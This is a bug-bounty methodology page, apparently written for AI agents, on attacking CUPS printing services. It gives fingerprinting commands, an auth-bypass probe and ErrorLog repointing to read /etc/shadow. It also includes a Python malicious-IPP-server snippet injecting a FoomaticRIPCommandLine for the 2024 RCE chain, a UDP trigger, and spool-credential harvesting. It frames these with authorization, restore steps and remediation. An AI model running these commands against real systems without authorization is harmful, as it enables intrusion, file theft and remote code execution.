---
technology: CUPS
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: print-infra
evidence: "2 writeups (see ../internal coverage ledger) — thin unit, upstream-weighted by design"
last-refresh: 2026-12-03
provenance: "corpus-mined from 2 writeups in the writeup corpus + upstream-verified: EvilSocket 'Attacking UNIX systems via CUPS Part I' (2024-09-26), jfrog.com CUPS RCE analysis, oligo.security mitigations post, Gentoo GLSA 201404-01 / CVE-2012-5519, the exploit-chain author's writeup blog, accessed 2026-11-12. CVE-to-component mapping checked against all four advisories (note: cups-browsed = CVE-2024-47176, NOT CVE-2024-47076 which is libcupsfilters). Enriched 2026-12-03 to the FastAPI methodology standard (triage table, config VULNERABLE/SECURE pairs, scope discipline, current-year CVE table, coverage closeout, References): current-year advisories verified against Ubuntu/Debian/Red Hat trackers and the OpenPrinting oss-security posts — CVE-2025-58060 (AuthType-bypass, fixed 2.4.13), CVE-2025-58364 (libcups null-deref, 2.4.13), CVE-2025-61915 (cupsd.conf OOB write, 2.4.15), CVE-2025-58436 (slow-client stall, 2.4.15), CVE-2025-64524 (cups-filters rastertopclx heap overflow). See ## References."
ht-source:
  - "rewritten from HackTricks (src/network-services-pentesting/pentesting-631-internet-printing-protocol-ipp.md), CC BY-NC 4.0, accessed 2026-11-13"
---

Companion page: [[cups|CUPS overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# CUPS Bug Bounty Methodology

**Scope:** cupsd on TCP 631 (web admin + IPP), cups-browsed on UDP 631, the cups-filters/libppd/libcupsfilters pipeline, and local abuse as an lp/lpadmin user. **Out of scope:** raw printer languages on TCP 9100 (jetdirect unit), vendor print managers.

**Authorization:** presumes written permission. The UDP chain **queues state on the target** (a printer object persists in the CUPS config) — flag queue/config changes as DESTRUCTIVE, and remove the malicious printer when done. Never print to a real physical device.

## Where the money is (triage priority)

Work these top-down on a fresh CUPS target. The top three are where full or near-full compromise comes from; the rest round out coverage and are frequently the only thing left once the 2024/2012 chains are patched.

| Priority | Class | CUPS shape | Typical severity |
|---|---|---|---|
| 1 | Pre-auth RCE — the 2024 cups-browsed chain | UDP 631 packet → attacker IPP server → injected PPD → `foomatic-rip` executes as `lp` (Phase 3) | Critical |
| 2 | Network auth bypass on exposed 631 | `Authorization: Basic …` accepted where `AuthType` is not Basic — CVE-2025-58060 (Phase 2) | High |
| 3 | Admin-authority → filesystem authority | lpadmin/web sets `ErrorLog` (CVE-2012-5519, < 1.6.2) → arbitrary read as cupsd (root on old installs); symlink `Listen` chmod (CVE-2024-35235) → world-writable chosen file → config control → RCE (Phase 5) | High |
| 4 | Filter memory-safety via crafted PPD | low-priv printer install through the web UI → heap overflow in a cups-filters binary running as `lp` — CVE-2025-64524 (`rastertopclx`) (Phase 2) | Medium–High |
| 5 | Document / credential disclosure | retained spool files under `/var/spool/cups`, `DeviceURI` creds in `printers.conf` backups (Phase 4.5) | Medium |
| 6 | Local queue/job exposure | `lpadmin`-group reads other users' pending documents (Phase 4) | Low–Medium |
| 7 | Daemon DoS | web-UI config OOB write (CVE-2025-61915, needs SystemGroup), slow-client stall (CVE-2025-58436) | Low–Medium |
| 8 | Anonymous info disclosure | version/printers/jobs on an open 631 web UI (Phase 2) | Low–Info |

## Noise and scope discipline — what NOT to do at volume

CUPS is a *stateful* target: the discovery chain plants a printer object, the config primitives rewrite the daemon's own configuration, and the spool holds other people's documents. Low-volume, single-request, reversible discipline is not a courtesy here — it is the difference between a clean finding and a wrecked print service.

- **One packet, not a sweep.** The Phase 3 trigger is a single unicast UDP packet to one authorized host. Do not broadcast to a subnet, and do not spray `cups-browsed` listeners across `198.51.100.0/24` — one injected printer per target, named so you can find and delete it.
- **Never trigger a real print.** The "Print Test Page" trigger runs your injected command; it must point at a benign, observable canary (a timestamped file write, a single callback to `ATTACKER_IP`), never at a physical device and never at a destructive action. Treat the test page itself as the state change it is.
- **DoS CVEs are read-about, not fired.** CVE-2025-61915 (OOB write) and CVE-2025-58436 (slow-client stall) crash or hang the root daemon. Confirm the *version* and config preconditions and report the exposure; do not demonstrate a crash on a shared or production scheduler unless the ROE explicitly authorizes a DoS test on that host.
- **Spool and config are other people's data.** Enumerate job IDs and inventory credential-bearing paths, but do not open, copy, or exfiltrate document contents beyond the minimum the proof needs, and never echo a recovered `DeviceURI` password into your notes or report body.
- **Restore everything.** Every `cupsctl` directive you change, every printer you add, must be reverted at the end — log the before/after values so the restore is auditable.

## Decision tree (one screen)

1. 631/tcp open (nmap `ipp`, `CUPS x.y` banner) → Phase 1 → web UI reachable → Phase 2.
2. 631/tcp loopback-only but you have a shell → forward it (chisel/ssh -L) → Phase 2.
3. 631/udp open|filtered with cups-browsed likely → Phase 3 (the 2024 chain) — check version gates first.
4. Local shell in `lp`/`lpadmin` groups → Phase 4 (ErrorLog read if < 1.6.2, queue enum otherwise).

## Phase 1 — Fingerprinting

```bash
nmap -sV -p 631 198.51.100.10          # 631/tcp open ipp  CUPS 2.4;  |_http-title: Home - CUPS 2.4.2
nmap -sU -p 631 198.51.100.10          # 631/udp open|filtered ipp  → cups-browsed candidate
curl -s http://198.51.100.10:631/ | head   # Home page leaks version; /admin asks for creds
lpstat -t                               # local: full printer + queue state
```

Observed marker: `631/tcp open ipp CUPS 2.4` with `Service Info: OS: Linux` — an *externally bound* 631 already means misconfiguration; one observed host also allowed **anonymous** web access and printing a test page.

Version → surface map:

| Version | Surface |
|---|---|
| CUPS < 1.6.2 | CVE-2012-5519: lpadmin-settable directives (ErrorLog) → file read/write as cupsd user (root on old installs) |
| CUPS ≤ 2.4.8 | CVE-2024-35235: symlinked `Listen` directive → cupsd chmods an attacker-chosen path world-writable → local privesc (Phase 5) |
| cups-browsed ≤ 2.0.1, libcupsfilters ≤ 2.1b1, libppd ≤ 2.1b1, cups-filters ≤ 2.0.1 | CVE-2024-47176 / -47076 / -47175 / -47177 chain → RCE as lp (Phase 3) |
| CUPS ≤ 2.4.12 | CVE-2025-58060: `Authorization: Basic` accepted where `AuthType` ≠ Basic → auth bypass (fixed 2.4.13); CVE-2025-58364: crafted printer attributes → libcups null-deref DoS (fixed 2.4.13) |
| CUPS ≤ 2.4.14 / cups-filters | CVE-2025-61915: SystemGroup member edits `cupsd.conf` via web UI → root-cupsd OOB write (fixed 2.4.15); CVE-2025-58436: slow client stalls cupsd (fixed 2.4.15); CVE-2025-64524: crafted PPD → `rastertopclx` heap overflow as `lp` |

A banner alone does not confirm a patch: distro package versions diverge from upstream (Ubuntu backports fixes into `2.4.7-1.2ubuntu7.x`, etc.), and the 2024 chain lives in *cups-filters/cups-browsed*, which version independently of `cupsd`. Decision point: the `CUPS x.y` string tells you the `cupsd` surface (Phase 2, Phase 5); it does **not** tell you whether `cups-browsed` is running or patched — settle Phase 3 from the UDP 631 probe and, where you have a shell, the `cups-browsed --version` / package query, not the TCP banner.

**Evidence to capture in Phase 1:** the raw `nmap -sV` line (service + version string), the `curl` Home-page banner, whether `/admin` returned a 401 or rendered anonymously, and the UDP 631 state. These four are your baseline — every later finding is reported as a diff against them.

NSE companions (added 2026-11-13, rewritten from HackTricks): the CUPS
script family adds queue-level recon to the version banner —
`nmap -sV -p 631 --script cups-info,cups-queue-info <target>` returns
model, printer state and queue statistics (`cups-info`) plus pending-job
enumeration (`cups-queue-info`) without touching the web UI; `--script
cups*` runs the whole family.

## Phase 2 — Web admin / 631-TCP surface

- `http://TARGET:631/` — Home (printers, jobs, version), `Administration` (config UI; lpadmin creds), `/admin/log/error_log` (log viewer).
- Anonymous UI access yields: printer names, queue depth, CUPS version — cheap recon, zero side effects.
- With lpadmin (UI or `cupsctl`), the observed ErrorLog primitive (CUPS < 1.6.2):

```bash
cupsctl ErrorLog="/var/log/cups/error_log"              # READ FIRST: record the original value to restore later
cupsctl ErrorLog="/etc/shadow"                          # repoint the error log
curl -s http://127.0.0.1:631/admin/log/error_log        # → file contents (cupsd runs as root)
# same read for /root/root.txt, app .env files, ssh keys
```

Expected output: the body of `/admin/log/error_log` is the target file verbatim (cupsd opened it as root), not the usual log lines — that substitution *is* the proof. **Evidence:** capture the repointed `cupsctl ErrorLog=…` command, the responding `curl` with the leaked bytes (redact secrets — a few identifying lines, not the whole `/etc/shadow`), and the restore command. Decision point: a 403 on `/admin/log/error_log` means you lack the admin boundary — fall back to the Phase 2 read-only recon and the auth-bypass test below before concluding the surface is dead.

**DESTRUCTIVE (config change):** restore `cupsctl ErrorLog="/var/log/cups/error_log"` afterwards.

### Network auth bypass — CVE-2025-58060 (verified: Ubuntu CVE page, fixed 2.4.13)

On CUPS ≤ 2.4.12 configured with an `AuthType` other than `Basic` (e.g. `Negotiate`/Kerberos — common on enterprise print servers), cupsd fails to verify the password carried in a `Basic` credential: an unauthenticated request that simply *presents* a `Basic` header is treated as authenticated. The test is one request against a protected location:

```bash
# baseline: no credentials → expect 401 on a protected admin op
curl -s -o /dev/null -w '%{http_code}\n' http://198.51.100.10:631/admin/
# bypass probe: send ANY Basic header (the password is not checked)
curl -s -o /dev/null -w '%{http_code}\n' -u 'anybody:anything' \
     --basic http://198.51.100.10:631/admin/
```

Decision point: if the baseline is 401 and the Basic probe returns 200/other-than-401 on a server whose scheme is not Basic, that is the bypass — pivot immediately to the ErrorLog primitive above and to printer management (an authenticated channel you did not earn). **Evidence:** both status lines, the `AuthType` from the config if you can read it, and the version banner placing the host ≤ 2.4.12. Report as a pre-auth privilege boundary bypass; do not brute-force the password — the point is that no valid password exists.

### Crafted-PPD filter overflow — CVE-2025-64524 (cups-filters `rastertopclx`)

A low-privileged user able to install a printer through the web UI (or anyone who reaches it via the auth bypass above) can supply a crafted PPD whose unvalidated `CompressData` length drives a heap buffer overflow in the `rastertopclx` filter when a job renders — the filter runs as `lp`, so the landing privilege matches the 2024 chain. This is a memory-safety finding, not a config one: confirm the cups-filters component is present and unpatched, report the install path and the crafted PPD, and gate any execution attempt (it needs a job to run) exactly as in Phase 3. Do not fuzz the filter at volume on a live scheduler.

### Config pair — the 631 access boundary (`cupsd.conf`)

The whole Phase 2 surface is governed by `cupsd.conf` location blocks. The failure mode is a daemon that listens on all interfaces and grants admin without auth; the remediation you cite in a report is a loopback bind and an authenticated `/admin`:

```apache
# VULNERABLE — admin reachable from the network, no auth, all interfaces
Listen *:631                      # or 0.0.0.0:631 — externally bound
<Location /admin>
  Order allow,deny
  Allow all                       # anonymous admin = ErrorLog primitive + printer install
</Location>

# SECURE — loopback only, authenticated admin, system-group gated
Listen localhost:631
<Location /admin>
  AuthType Default                # Basic maps a real system credential; keep it Basic (CVE-2025-58060)
  Require user @SYSTEM
  Order allow,deny
  Allow localhost
</Location>
```

Anonymous `Allow all` on `/admin` is itself the finding (it hands you the ErrorLog read and printer install); an externally-bound `Listen *:631` is the exposure that turns every other Phase-2/3 lane into a remote one. Report both as misconfigurations even when every CVE above is patched.

## Phase 3 — The 2024 CUPS chain (UDP 631 → RCE as lp)

Preconditions (all four must hold on unpatched components): cups-browsed running and bound `INADDR_ANY:631/udp`; libcupsfilters/libppd unpatched (PPD written from IPP attributes); foomatic-rip with `FoomaticRIPCommandLine` honored; a job printed to the injected printer to trigger execution. Chain, per the advisories:

1. **CVE-2024-47176 (cups-browsed ≤ 2.0.1)** — a single unauthenticated UDP packet to 631 (broadcast or **unicast**, the listener does not differentiate) naming an attacker IPP URL makes the target fetch printer attributes.
2. **CVE-2024-47076 (libcupsfilters ≤ 2.1b1)** — `cfGetPrinterAttributes5` accepts the malicious attributes unsanitized.
3. **CVE-2024-47175 (libppd ≤ 2.1b1)** — `ppdCreatePPDFromIPP2` writes them into a PPD; a `"\n` inside an attribute value (e.g. `printer-more-info`) escapes the quoted field and injects a new PPD line.
4. **CVE-2024-47177 (cups-filters ≤ 2.0.1)** — `foomatic-rip` executes the injected `*FoomaticRIPCommandLine` when a job runs. CVSS 9.9.

Observed shape for steps 1–3, using the python `ippserver` library:

```python
class MaliciousPrinter(behaviour.StatelessPrinter):
    def __init__(self, command):
        self.command = command
        super().__init__()
    def printer_list_attributes(self):
        return {
            (SectionEnum.printer, b'printer-uri-supported', TagEnum.uri): [self.printer_uri],
            (SectionEnum.printer, b'printer-more-info', TagEnum.uri): [
                f'"\n*FoomaticRIPCommandLine: "{self.command}"\n*cupsFilter2 : '
                '"application/pdf application/vnd.cups-postscript 0 foomatic-rip'.encode()],
        }
# serve it (e.g. ippserver on port 12345), then make the target install the printer:
#   echo 0 | nc -u -q1 TARGET_IP 631    # or the PoC's packet: ipp://ATTACKER_IP:12345/printers/whatever
```

Trigger (the step everyone forgets): execution happens **only when a job prints**. Options: wait for a user, or use the web UI — `Printers → <malicious printer> → Maintenance → Print Test Page` (done exactly this way, with anonymous access to 631, in an observed engagement). Result: command execution as `lp`.

**Evidence to capture (Phase 3):** the single UDP packet (or its hex), the attacker IPP server log showing the target's `Get-Printer-Attributes` fetch, the written PPD on the target if you can read it (the injected `*FoomaticRIPCommandLine` line is the smoking gun), and the benign canary your command fired (a timestamped file, one callback). The chain's severity is carried by the fetch + the injected directive; you do not need a destructive payload to prove RCE — a `id > /tmp/<marker>` landing as `lp` is a complete proof.

### Config pair — the injected directive and the listener that accepts it

```
# VULNERABLE (cups-browsed.conf) — legacy discovery trusts any UDP source
BrowseRemoteProtocols dnssd cups    # 'cups' = the CVE-2024-47176 legacy protocol
BrowseAllow all                     # accept attribute fetches from anywhere

# SECURE — legacy protocol off (the vendor response many distros shipped)
BrowseRemoteProtocols none          # or dnssd only; disable/stop cups-browsed entirely
```

```
# The injected PPD the chain writes (what you are proving exists), vs a clean PPD:
# VULNERABLE — attacker IPP attribute escapes the quoted field and adds a filter line
*FoomaticRIPCommandLine: "<attacker command>"
*cupsFilter2: "application/pdf application/vnd.cups-postscript 0 foomatic-rip"

# SECURE — a legitimate PPD carries no FoomaticRIPCommandLine reaching a shell;
# patched libppd/libcupsfilters sanitise IPP attributes before they become PPD lines
```

**DESTRUCTIVE:** the installed printer persists in the CUPS config — delete it (`lpadmin -x <printer>` or admin UI) after testing. Mitigations to report: disable cups-browsed, block/avoid UDP 631 exposure, patch cups/cups-filters ≥ the Sept–Oct 2024 releases.

## Phase 4 — Local lp/lpadmin post-foothold

```bash
id                                   # lp (use printers), lpadmin (manage printers/jobs)
lpstat -p -d                         # printers + default
lpstat -o                            # pending jobs (other users' documents = data exposure)
lpadmin -p example-printer -o        # manage (lpadmin-group only)
cupsctl                              # read current directives (add one to change them)
```

Group meanings as observed: `lp` — enable/use printers; `lpadmin` — manage printers and **other users' pending jobs**. On < 1.6.2 add the Phase 2 ErrorLog read; otherwise document queue/document exposure.

## Phase 4.5 — Retained job files and printer URIs: document disclosure (added 2026-11-13)

Rewritten from HackTricks; mechanics checked against CUPS documentation.

**Retained spool data.** When CUPS keeps job files, the document you want is
on disk under `/var/spool/cups` as `d00001-001`-style names (job 1,
document 1; more digits for larger job IDs). The directory commonly permits
traversal but denies listing, so a blind `find` misses a readable file whose
job number you know. Get the numbers from the scheduler itself:
`lpstat -h localhost -W completed -o` lists completed job IDs (`-W` must
precede `-o`), then check permissions on the matching `d…` path before
opening it. Two gating facts for the report: `PreserveJobFiles` controls
retention and its default has varied across releases — job *history* alone
does not mean the document data is still on disk — and the scheduler may
restrict which jobs a caller can list. A document that prints a credential
is a lead, not a compromise: access to the account still needs password
reuse to be real.

**Printer URIs carrying credentials.** A `DeviceURI` in `printers.conf` can
embed a printer username and password. The active `/etc/cups/printers.conf`
is permission-restricted precisely for this, but backup copies, caches, and
deployment-tool snapshots often are not — inventory the path and note the
credential's presence without echoing its value; using it against a more
privileged account needs independent proof of reuse plus a working
authentication.

## Phase 5 — Local privilege escalation: CVE-2024-35235 (added 2026-11-13)

Verified against the Debian tracker/Ubuntu record (OpenPrinting CUPS ≤ 2.4.8,
patched upstream in commit ff1f8a62): when `cupsd` starts with a `Listen`
directive pointing at a **symbolic link**, the daemon chmods the target —
an attacker-chosen path becomes world-writable, and cupsd often runs as
root. On Ubuntu the AppArmor context limits which files are reachable, but
the same research demonstrated the full chain there: the symlink chmod leads
to control of `cupsd.conf`/`cups-files.conf`, whose `User`/`Group`
directives plus a PPD with `FoomaticRIPCommandLine` yield command execution
as an arbitrary user — and full root on Ubuntu. Engagement framing: this is
a local lane for whoever can influence or race the config (win the bind-time
race, plant the symlink), sibling to the Phase 2/3 network lanes, and the
"world-writable file of your choice" primitive is the finding even where
the full chain does not land.

## Lab note — ippeveprinter for client-side tests (added 2026-11-13)

CUPS ships its own rogue-printer server (no hardware needed): `ippeveprinter`
advertises an IPP Everywhere printer over DNS-SD, can demand HTTP Basic auth
via PAM (`-A`), write rendered jobs to a directory (`-D <dir>`), execute a
helper per printed document (`-c <command>`), keep spooled documents
(`-k`), and pick its port (`-p`) — flags verified against its man page.
Use it to test how clients (and users) behave against unknown printers,
credential prompts, and job handling — the benign counterpart to the
Phase 3 `ippserver` chain.

## Verified CVE quick table

Weighted to current-year advisories; each row is a *technique gate*, not archaeology. Fixed versions are upstream OpenPrinting numbers — **distro packages diverge**, so confirm against the vendor tracker (Appendix references) before asserting a host is patched. CVSS values vary by scorer; where they conflict the cell notes it.

| Component | CVE | Technique it gates | Fixed (upstream) | Lands as |
|---|---|---|---|---|
| cupsd (libcups) | **CVE-2025-58060** | `Authorization: Basic` accepted where `AuthType` ≠ Basic → network auth bypass (Phase 2); CVSS 8.0 | 2.4.13 | pre-auth → admin |
| libcups | **CVE-2025-58364** | crafted/unsafe printer attributes → null-deref DoS of libcups consumers | 2.4.13 | remote DoS |
| cupsd | **CVE-2025-61915** | SystemGroup member edits `cupsd.conf` via web UI → root-cupsd out-of-bounds write (local DoS); CVSS ~6.0 (RH 6, NVD 6.7) | 2.4.15 | local DoS |
| cupsd | **CVE-2025-58436** | slow-sending client stalls the daemon → remote DoS | 2.4.15 | remote DoS |
| cups-filters | **CVE-2025-64524** | crafted PPD installed via web UI → `rastertopclx` heap overflow when a job renders; CVSS 5.5–6.4 (preliminary) | see cups-filters advisory/commit `956283c7…` | code exec/DoS as `lp` |
| cups + cups-filters | CVE-2024-47176 / -47076 / -47175 / -47177 | the 2024 UDP-631 → PPD-injection → `foomatic-rip` chain (Phase 3); CVSS 9.9 | Sept–Oct 2024 releases | pre-auth RCE as `lp` |
| cupsd | CVE-2024-35235 | symlinked `Listen` → cupsd chmods a chosen path world-writable → local privesc (Phase 5) | > 2.4.8 (commit `ff1f8a62`) | local → root (Ubuntu) |
| cupsd | CVE-2012-5519 *(context only, >1 yr)* | lpadmin-settable `ErrorLog` → arbitrary file read/write as cupsd (root on era defaults) | 1.6.2 | local → root |

## Disclosure notes

- The 2024 chain is unauthenticated **from the network** but lands as `lp` — report as pre-auth RCE with low-privilege landing, and check whether the `lp` user's spool access or config write leads further (old installs: cupsd-as-root directives).
- CVE-2012-5519 needs an lpadmin-class author (local group or UI creds) — it is a local privilege escalation to the cupsd user (root on defaults of that era), not remote.
- Anonymous 631 web access alone is an information-disclosure finding (versions, printers, jobs), even when both chains are patched.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the request, the result, and the boundary you chose not to cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| 631 is reachable off-host | both `nmap -sV -p 631` (TCP) and `-sU -p 631` (UDP) show closed/filtered from outside, and the daemon binds `localhost` in `cupsd.conf` |
| The admin boundary falls without credentials | `/admin` returns 401 anonymously **and** the CVE-2025-58060 Basic-header probe still returns 401 on the target's `AuthType` |
| An admin-class directive reads arbitrary files | `ErrorLog` cannot be repointed (≥ 1.6.2) or the leaked read is denied — and no other directive yields a file primitive |
| A network packet reaches `foomatic-rip` | cups-browsed is absent/stopped, or its components are ≥ the Sept–Oct 2024 releases, so no injected PPD is written and no job executes a `FoomaticRIPCommandLine` |
| A crafted PPD corrupts a filter | cups-filters is patched past CVE-2025-64524 (or `rastertopclx` is not reachable from an installable PPD) |
| A local user escalates via the config | `Listen` cannot be symlink-raced (CVE-2024-35235 patched), and `cupsd.conf`/`cups-files.conf` are not writable by your group |
| Other users' documents/credentials are exposed | retained spool files are unreadable to you and no `DeviceURI` credential survives in a readable `printers.conf` copy or backup |

The claim you can rarely close from outside: whether `cups-browsed` is running and patched on a host whose UDP 631 is filtered at the network edge. Name it as a residual-risk item on the host owner (confirm the component version on the box), not a property you proved from the wire.

## Appendix A — Tool mapping (prose)

- **nmap** — `-sV -p 631` / `-sU -p 631` fingerprinting; http-robots/http-title probes give the CUPS version.
- **curl** — web UI and `/admin/log/error_log` interaction.
- **cupsctl** — read/set cupsd directives from a shell.
- **lpstat / lpadmin / lp / cancel** — queue enumeration, printer management, test-page trigger, cleanup.
- **ippserver (python library)** — the malicious IPP server for the 2024 chain; the public PoCs wrap the class above.
- **ippeveprinter** — CUPS' own benign rogue-printer server for client-side tests (Lab note).
- **chisel / ssh -L** — forwarding loopback 631 to your browser.

## References

Primary sources consulted for the 2026-12-03 enrichment (current-year advisories verified against vendor trackers; distro package numbers differ from upstream — confirm per host):

- Ubuntu CVE tracker — CVE-2025-58060 (AuthType auth bypass; fixed 2.4.13, CVSS 8.0) — https://ubuntu.com/security/CVE-2025-58060
- Debian / Ubuntu trackers — CVE-2025-58364 (libcups null-deref via printer attributes; fixed 2.4.13) — https://security-tracker.debian.org/tracker/CVE-2025-58364 ; https://ubuntu.com/security/CVE-2025-58364
- Red Hat CVE page & OpenPrinting oss-security post — CVE-2025-61915 (cupsd.conf OOB write via web UI; patched 2.4.15, GHSA-hxm8-vfpq-jrfc) — https://access.redhat.com/security/cve/CVE-2025-61915 ; https://openwall.com/lists/oss-security/2025/11/27/5
- Ubuntu USN-7912-1 — CVE-2025-58436 (slow-client stall DoS; fixed upstream 2.4.15) — https://ubuntu.com/security/notices/USN-7912-1
- Red Hat CVE page — CVE-2025-64524 (cups-filters `rastertopclx` heap overflow via crafted PPD, runs as `lp`; commit `956283c7…`) — https://access.redhat.com/security/cve/CVE-2025-64524
- Ubuntu CVE tracker & USN-7042/7043 — the 2024 chain, CVE-2024-47176 (cups-browsed binds INADDR_ANY:631/udp) and siblings -47076/-47175/-47177 — https://ubuntu.com/security/CVE-2024-47176
- Debian tracker — CVE-2024-35235 (symlinked `Listen` chmod; patched upstream commit `ff1f8a62`, ≤ 2.4.8) — https://security-tracker.debian.org/tracker/CVE-2024-35235
- Gentoo GLSA 201404-01 — CVE-2012-5519 (ErrorLog directive file read, < 1.6.2; included for one-line context only)

Technique and default-behaviour grounding (accessed for the original 2026-11 build, re-cited here): EvilSocket "Attacking UNIX systems via CUPS" (2024-09-26); JFrog and Oligo Security chain analyses; OpenPrinting/cups and OpenPrinting/cups-filters upstream repositories and `cupsd.conf`/`cups-browsed.conf`/`ippeveprinter(1)` documentation.
